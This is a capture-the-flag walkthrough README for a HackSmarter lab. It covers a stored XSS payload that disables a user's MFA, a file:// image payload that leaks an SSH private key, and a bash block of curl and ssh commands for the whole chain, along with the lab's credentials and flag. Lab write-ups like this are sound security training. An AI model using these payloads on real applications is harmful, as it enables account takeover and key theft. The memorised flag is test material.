<div align="center">

<img src="assets/embedded-hero.png" alt="Embedded — HackSmarter Labs Web App to SSH CTF walkthrough" width="920"/>

# Embedded — HackSmarter Labs Walkthrough

**HackSmarter Cloud → Stored XSS → MFA Bypass → File Read → SSH** · **Web Application · Authentication · Sensitive File Disclosure · SSH**

[![Platform](https://img.shields.io/badge/PLATFORM-HackSmarter%20Labs-0061ff?style=for-the-badge)](https://www.hacksmarter.org/)
[![Category](https://img.shields.io/badge/CATEGORY-Web%20%2F%20Auth%20%2F%20SSH-0ea5e9?style=for-the-badge)](#)
[![Status](https://img.shields.io/badge/STATUS-FLAG%20CAPTURED-22c55e?style=for-the-badge)](#)
[![Author](https://img.shields.io/badge/AUTHOR-Sharat%20S%20Unnithan-111827?style=for-the-badge&logo=github)](https://github.com/SHARAT-S-UNNITHAN)

**Target:** `10.1.49.193` (`http://10.1.49.193:8080`, SSH `:2222`)  
**Date:** 2026-12-23 UTC  
**Author:** [Sharat S Unnithan](https://github.com/SHARAT-S-UNNITHAN)

[📖 Full Walkthrough](Guide.md) · [✅ Answer](answers.txt) · [🗂 Evidence](evidence/) · [📝 Plain-Text Notes](Embedded_Walkthrough.txt)

</div>

---

## 🏆 Answer at a Glance

| Question | Answer | Where it came from |
| :--- | :--- | :--- |
| **What is the flag?** | `HSM{3xpL0iT_Ch41n_M4st3R}` | `/home/tommy/flag.txt` on `10.1.49.193`, read after authenticating as `tommy` over SSH on port `2222` with the private key disclosed by the report renderer. |

> **Public-release note:** The required flag is published above as the lab deliverable. Tommy's SSH private key, raw HTTP responses containing key material, session cookies, raw captures and the attacker VPN IP (`<ATTACKER_IP>`) are redacted and remain outside this repository. **No cleanup was performed in the live lab, and no cleanup verification is claimed.**

---

## 🗺️ Attack Path

```mermaid
flowchart TD
    A["Recon 10.1.49.193<br/>22 OpenSSH 9.6p1 Ubuntu<br/>2222 OpenSSH 10.0p2 Debian<br/>8080 Gunicorn — HackSmarter Cloud"] --> B["Login as provisioned user brian<br/>brian:HackSmarter123! → /dashboard"]
    B --> C["Enumerate usernames.txt (501 entries)<br/>Test leaked password cJ2yxWMs3XEHbO against tommy"]
    C --> D["tommy password valid<br/>302 → /mfa (TOTP required)<br/>session is pre-MFA only"]
    B --> E["Message composer supports HTML<br/>POST /messages/send → recipient=tommy"]
    E --> F["Stored XSS payload:<br/>script fetch('/api/mfa/disable',<br/>{method:'POST',credentials:'include'})"]
    F --> G["MFA disabled for tommy<br/>login → /dashboard<br/>Security Status: MFA is Disabled"]
    D --> G
    G --> H["POST /dashboard/report<br/>report_html=&lt;img src='file:///home/tommy/.ssh/id_rsa'&gt;"]
    H --> I["Response embeds local file as<br/>data:image/...;base64 — decode → SSH private key"]
    I --> J["chmod 600 key.raw<br/>ssh -i key.raw -p 2222 tommy@10.1.49.193"]
    J --> K["uid=1000(tommy)<br/>ls -la → flag.txt"]
    K --> L["FINAL FLAG<br/>HSM{3xpL0iT_Ch41n_M4st3R}"]
```

```text
10.1.49.193: 22 (OpenSSH 9.6p1 Ubuntu), 2222 (OpenSSH 10.0p2 Debian), 8080 (Gunicorn)
  ──▶ login as brian:HackSmarter123! (provisioned standard user) → /dashboard
  ──▶ leaked password cJ2yxWMs3XEHbO is valid for tommy → 302 /mfa
  ──▶ as brian: POST /messages/send recipient=tommy
      body=<script>fetch("/api/mfa/disable",{method:"POST",credentials:"include"})</script>
  ──▶ stored XSS executes in tommy's session → MFA disabled
  ──▶ tommy login no longer prompts MFA → /dashboard ("MFA is Disabled")
  ──▶ POST /dashboard/report report_html=<img src="file:///home/tommy/.ssh/id_rsa">
  ──▶ base64 data URI decoded → tommy's OpenSSH private key
  ──▶ chmod 600 key.raw && ssh -i key.raw -p 2222 tommy@10.1.49.193
  ──▶ /home/tommy/flag.txt → HSM{3xpL0iT_Ch41n_M4st3R}
```

---

## 📸 Screenshot Walkthrough

> All screenshots are sanitized terminal renders derived from the actual lab console transcripts. The final flag is shown in the final screenshots; the attacker VPN address is redacted as `<ATTACKER_IP>`. Private key material and raw HTTP responses remain outside this repository.

<table>
  <tr>
    <td width="33%" valign="top">
      <img src="assets/screenshots/01-recon.png" alt="Nmap scan of 10.1.49.193 showing ports 22, 2222, 8080 and Gunicorn redirect to /login"/>
      <br/><sub><b>01 · Recon</b> — `10.1.49.193` exposes SSH on 22 and 2222 plus Gunicorn on 8080 redirecting to `/login`.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/02-brian-dashboard.png" alt="Login as provisioned user brian and enumerate dashboard links and message composer"/>
      <br/><sub><b>02 · Access as brian</b> — Provisioned account `brian:HackSmarter123!` lands on `/dashboard`; the app has a message composer with an HTML-supported body.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/03-xss-mfa-disable.png" alt="Leaked password valid for tommy requiring MFA; stored XSS message calls /api/mfa/disable"/>
      <br/><sub><b>03 · MFA bypass</b> — Leaked password `cJ2yxWMs3XEHbO` is valid for `tommy`, but login requires TOTP. A message to `tommy` with a script tag calls `/api/mfa/disable` in tommy's session context.</sub>
    </td>
  </tr>
  <tr>
    <td width="33%" valign="top">
      <img src="assets/screenshots/04-tommy-dashboard.png" alt="tommy dashboard after MFA was disabled, showing MFA is Disabled and dashboard report link"/>
      <br/><sub><b>04 · tommy dashboard</b> — After the stored XSS, `tommy` logs directly into `/dashboard` (no MFA prompt), and Security Status shows **MFA is Disabled**.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/05-report-file-read.png" alt="POST dashboard report with file:// id_rsa renders data URI; key redacted and SSH login as tommy on 2222 succeeds"/>
      <br/><sub><b>05 · Report file read → SSH</b> — `POST /dashboard/report` with `report_html=&lt;img src="file:///home/tommy/.ssh/id_rsa"&gt;` embeds the local file as a base64 data URI. Decoding yields tommy's key; after `chmod 600`, SSH on port 2222 succeeds as `uid=1000(tommy)`.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/06-ssh-flag.png" alt="SSH shell as tommy reading /home/tommy/flag.txt with flag HSM{3xpL0iT_Ch41n_M4st3R}"/>
      <br/><sub><b>06 · SSH → flag.txt</b> — In `/home/tommy`, `ls -la` shows `flag.txt`; `cat flag.txt` returns `HSM{3xpL0iT_Ch41n_M4st3R}`.</sub>
    </td>
  </tr>
  <tr>
    <td width="33%" valign="top">
      <img src="assets/screenshots/07-answers-summary.png" alt="Embedded final flag summary"/>
      <br/><sub><b>07 · Answer summary</b> — Final flag: `HSM{3xpL0iT_Ch41n_M4st3R}` from `/home/tommy/flag.txt`.</sub>
    </td>
    <td width="33%" valign="top"></td>
    <td width="33%" valign="top"></td>
  </tr>
</table>

---

## 🧭 Key Findings

| Step | Finding | Why it matters |
| :--- | :--- | :--- |
| **Exposure** | Ports 22, 2222 (SSH) and 8080 (Gunicorn — HackSmarter Cloud) | Web app is the entry point; secondary SSH daemon on 2222 hosts the target user |
| **Provisioned account** | `brian:HackSmarter123!` → `/dashboard` | Gives an authenticated user who can send HTML messages |
| **Leaked credential** | `cJ2yxWMs3XEHbO` is valid for `tommy` | Account takeover blocked only by TOTP MFA |
| **Stored XSS / CSRF** | Message body HTML executes `fetch("/api/mfa/disable",{method:"POST",credentials:"include"})` | Runs as tommy's session and disables MFA without knowing the TOTP secret |
| **Report renderer** | `POST /dashboard/report` resolves `file://` images into base64 data URIs | Local file disclosure of arbitrary readable files as the app user |
| **Key disclosure** | `/home/tommy/.ssh/id_rsa` read via `file://` | Grants SSH access to port 2222 as `tommy` |
| **Final target** | `/home/tommy/flag.txt` | `HSM{3xpL0iT_Ch41n_M4st3R}` |

---

## 📁 Repository Structure

```text
Embedded/
├── README.md                     ← overview, answer, attack path, screenshots
├── Guide.md                      ← full step-by-step walkthrough
├── answers.txt                   ← final flag + chain summary
├── Embedded_Walkthrough.txt      ← plain-text walkthrough notes
├── .gitignore                    ← blocks private keys, cookies, captures, binaries
├── assets/
│   ├── embedded-hero.png         ← hero banner
│   └── screenshots/
│       ├── 01-recon.png
│       ├── 02-brian-dashboard.png
│       ├── 03-xss-mfa-disable.png
│       ├── 04-tommy-dashboard.png
│       ├── 05-report-file-read.png
│       ├── 06-ssh-flag.png
│       └── 07-answers-summary.png
└── evidence/
    ├── recon_scope_redacted.txt
    ├── brian_login_redacted.txt
    ├── tommy_xss_mfa_bypass_redacted.txt
    ├── report_file_read_redacted.txt
    └── ssh_flag_redacted.txt
```

---

## ⚠️ Private Artifacts Not Included — and Why

> The following are **not** committed to this public repository and remain in private engagement storage:

| Artifact | Why Not Published |
|---|---|
| Tommy's OpenSSH private key (`key.raw`) | Live credential material; publishes full SSH access to the target |
| Raw HTTP response containing the base64 key | Contains the same private key material |
| Session cookies / pre-MFA session values | Live session tokens; redacted in evidence |
| Raw console captures and raw screenshots | Could contain session data or unrelated system detail |
| Attacker VPN/tunnel IP and callback details | Infrastructure-specific; redacted as `<ATTACKER_IP>` |

> **Why this is safe for the walkthrough:** Every private artifact is represented by a sanitized evidence transcript, the exact request/command used, and an explanation of what it demonstrated. A reader can reproduce the technique in an authorized lab without the repository distributing live key material or session cookies.

> **No cleanup is claimed:** the live lab run did not include a cleanup phase. The sent message and disabled MFA state remain on the lab instance.

> **This walkthrough is for authorized lab assessment and defensive learning only.** Do not run these techniques against systems you do not own or have explicit written permission to test.

---

## 🚀 Quick Start — Reproducing in the Lab

```bash
# 0. Target
#    10.1.49.193  ->  web :8080, SSH :22 and :2222

# 1. Recon
nmap -Pn -n -p 22,2222,8080 10.1.49.193

# 2. Login as the provisioned standard user
curl -s -c bcookies.txt -D - -o /dev/null \
  -d 'username=brian&password=HackSmarter123!' \
  http://10.1.49.193:8080/login
# → 302 /dashboard

# 3. Confirm tommy's leaked password is valid but gated by MFA
curl -s -c tcookies.txt -D - -o /dev/null \
  -d 'username=tommy&password=cJ2yxWMs3XEHbO' \
  http://10.1.49.193:8080/login
# → 302 /mfa

# 4. As brian, send a stored XSS message to tommy that disables MFA
BODY='<script>fetch("/api/mfa/disable",{method:"POST",credentials:"include"})</script>'
curl -s -b bcookies.txt -c bcookies.txt \
  --data-urlencode 'recipient=tommy' --data-urlencode "body=$BODY" \
  http://10.1.49.193:8080/messages/send

# 5. Login as tommy (MFA now disabled) → /dashboard
curl -s -c tcookies.txt -D - -o /dev/null \
  -d 'username=tommy&password=cJ2yxWMs3XEHbO' \
  http://10.1.49.193:8080/login

# 6. Local file disclosure via the report renderer
curl -s -b tcookies.txt \
  --data-urlencode 'report_html=<img src="file:///home/tommy/.ssh/id_rsa">' \
  http://10.1.49.193:8080/dashboard/report -o report_resp.html
# Extract the base64 data:image/... URI from report_resp.html and decode to key.raw

# 7. SSH on port 2222 and read the flag
chmod 600 key.raw
ssh -i key.raw -p 2222 -o StrictHostKeyChecking=no tommy@10.1.49.193 'id; ls -la; cat flag.txt'
# → uid=1000(tommy) ... HSM{3xpL0iT_Ch41n_M4st3R}
```

---

## 📚 References

- **Platform:** [HackSmarter Labs](https://www.hacksmarter.org/)
- **Web stack:** Gunicorn / HackSmarter Cloud (port 8080)
- **Vulnerability classes:** Stored XSS, CSRF/authenticated API abuse, local file disclosure via HTML rendering
- **SSH:** OpenSSH on port 2222 (Debian)
- **Full step-by-step walkthrough:** [Guide.md](Guide.md)
- **Sanitized transcripts:** [evidence/](evidence/)
- **Required answer:** [answers.txt](answers.txt)

---

*Private engagement material is excluded per the "Private Artifacts Not Included — and Why" policy above. Screenshots are sanitized terminal renders of the lab transcripts.*
